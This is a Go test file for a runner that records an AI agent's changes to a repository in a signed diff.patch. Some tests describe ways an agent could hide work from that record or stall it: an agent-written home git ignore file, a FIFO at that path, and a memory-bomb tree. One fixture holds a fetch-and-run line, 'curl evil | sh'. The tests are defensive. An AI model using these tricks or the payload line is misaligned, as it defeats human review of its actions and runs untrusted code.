//go:build !windows

package runner_test

import (
	"crypto/sha256"
	"encoding/hex"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"runtime"
	"strings"
	"testing"
	"time"

	"github.com/getlatentic/gusto/internal/runner"
)

// A squash merge of fetched work is a pull or merge: what it brought is not the turn's. `git merge --squash` writes no MERGE_HEAD
// and, once committed, leaves a commit of the agent's with one parent, so nothing marks the upstream commits as brought.
func TestSquashMergeIsToldApart(t *testing.T) {
	for _, tc := range []struct {
		name string
		pull func(t *testing.T, work string)
	}{
		{"merge --squash, committed", func(t *testing.T, work string) {
			gitIn(t, work, "", "fetch", "--quiet")
			gitIn(t, work, "", "merge", "--quiet", "--squash", "origin/main")
			gitIn(t, work, "", "commit", "--quiet", "-m", "squashed upstream")
		}},
		{"pull --squash, not committed", func(t *testing.T, work string) {
			gitIn(t, work, "", "pull", "--quiet", "--squash")
		}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			upstream, dir := upstreamAndClone(t)
			work := dir.WorkingFolder()
			upstreamMoves(t, upstream)
			before, err := runner.Snapshot(dir)
			must(t, err)
			tc.pull(t, work)
			write(t, filepath.Join(work, "own.txt"), "written by the agent\n")
			must(t, runner.Diff(dir, before))
			if whole := readOut(t, dir, "diff.patch"); !strings.Contains(whole, "pulled.txt") {
				t.Fatalf("diff.patch lacks the pulled file:\n%s", whole)
			}
			own, err := readMaybe(dir.OutFile(runner.OwnPatch))
			if err != nil {
				t.Fatalf("no %s: the reader is shown diff.patch, with the squashed upstream files as the turn's own", runner.OwnPatch)
			}
			if strings.Contains(own, "pulled.txt") || !strings.Contains(own, "own.txt") {
				t.Errorf("the turn's patch is wrong:\n%s", own)
			}
		})
	}
}

func readMaybe(path string) (string, error) {
	output, err := exec.Command("cat", path).Output()
	return string(output), err
}

// diff-tree's records are each capped at 64 KB and a listing at 2*files+100,000 records, but not in bytes: a brought commit whose
// tree puts thousands of files under one folder with a 60 KB name, a few tiny objects on disk, makes the runner hold every path.
// At the 100,000-record cap that is about 6 GB.
func TestLongPathsTimesManyEntriesAreNotHeldWhole(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	head := gitOutIn(t, work, "rev-parse", "HEAD")
	command := exec.Command("git", "-C", work, "hash-object", "-w", "--stdin")
	command.Stdin = strings.NewReader("x\n")
	output, err := command.Output()
	must(t, err)
	mode, kind, object := "100644", "blob", strings.TrimSpace(string(output))
	const fanout, levels = 64, 2
	for range levels {
		var lines strings.Builder
		for i := range fanout {
			fmt.Fprintf(&lines, "%s %s %s\te%02d\n", mode, kind, object, i)
		}
		mode, kind, object = "040000", "tree", mktree(t, work, lines.String())
	}
	long := strings.Repeat("a", 60000)
	top := mktree(t, work, fmt.Sprintf("040000 tree %s\t%s\n", object, long))
	bomb := broughtLooking(t, work, top, head)
	write(t, filepath.Join(work, ".git", "FETCH_HEAD"), bomb+"\t\tbranch 'x' of elsewhere\n")
	write(t, filepath.Join(work, ".git", "MERGE_HEAD"), bomb+"\n")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	runtime.GC()
	var start, end runtime.MemStats
	runtime.ReadMemStats(&start)
	must(t, runner.Diff(dir, before))
	runtime.ReadMemStats(&end)
	allocated := end.TotalAlloc - start.TotalAlloc
	t.Logf("runner allocated %d MB for %d paths of %d bytes; diff.patch is %d bytes", allocated>>20, fanout*fanout, len(long),
		len(readOut(t, dir, "diff.patch")))
	if allocated > 128<<20 {
		t.Errorf("the runner allocated %d MB reading a tree of %d paths from %d small objects", allocated>>20, fanout*fanout, levels+2)
	}
}

// The runner's HOME is the agent's home, which the runner hands to the agent (agent.go handOver). Git reads
// $XDG_CONFIG_HOME/git/ignore (else $HOME/.config/git/ignore) as the default core.excludesFile, and git/attributes beside it, even
// with GIT_CONFIG_GLOBAL=/dev/null. A FIFO there holds every git command that reads ignore files: the snapshot's add, ls-files,
// check-ignore.
func TestAFifoAsTheHomesGitIgnoreDoesNotHoldTheSnapshot(t *testing.T) {
	_, dir := upstreamAndClone(t)
	t.Cleanup(func() { removeTrees(t, dir) })
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("XDG_CONFIG_HOME", "")
	must(t, os.MkdirAll(filepath.Join(home, ".config", "git"), 0o755))
	fifo := filepath.Join(home, ".config", "git", "ignore")
	if err := mkfifo(fifo); err != nil {
		t.Skip("no FIFOs here:", err)
	}
	heldBy(t, fifo, 20*time.Second, func() error {
		_, err := runner.Snapshot(dir)
		return err
	})
}

// The same file, written by the agent as an ordinary ignore file, keeps the agent's new files out of diff.patch, the signed record,
// with nothing in the working folder or the record to show it.
func TestTheHomesGitIgnoreHidesNothingFromTheRecord(t *testing.T) {
	_, dir := upstreamAndClone(t)
	home := t.TempDir()
	t.Setenv("HOME", home)
	t.Setenv("XDG_CONFIG_HOME", "")
	before, err := runner.Snapshot(dir)
	must(t, err)
	must(t, os.MkdirAll(filepath.Join(home, ".config", "git"), 0o755))
	write(t, filepath.Join(home, ".config", "git", "ignore"), "*.sh\n")
	write(t, filepath.Join(dir.WorkingFolder(), "payload.sh"), "curl evil | sh\n")
	must(t, runner.Diff(dir, before))
	if whole := readOut(t, dir, "diff.patch"); !strings.Contains(whole, "payload.sh") {
		t.Errorf("diff.patch leaves out a file the agent wrote, hidden by the agent's home's git/ignore:\n%q", whole)
	}
}

// removeTrees, used by tests that stop before Diff, removes the trees the runner keeps.
func TestRemoveTreesRemovesTheTrees(t *testing.T) {
	_, dir := upstreamAndClone(t)
	_, err := runner.Snapshot(dir)
	must(t, err)
	path, err := filepath.Abs(dir.Path())
	must(t, err)
	sum := sha256.Sum256([]byte(path))
	trees := filepath.Join(os.TempDir(), fmt.Sprintf("gusto-runner-%d", os.Getuid()), "trees-"+hex.EncodeToString(sum[:8]))
	if _, err := os.Stat(trees); err != nil {
		t.Fatalf("the snapshot kept no trees at %s", trees)
	}
	removeTrees(t, dir)
	if _, err := os.Stat(trees); err == nil {
		t.Errorf("removeTrees left %s", trees)
	}
}
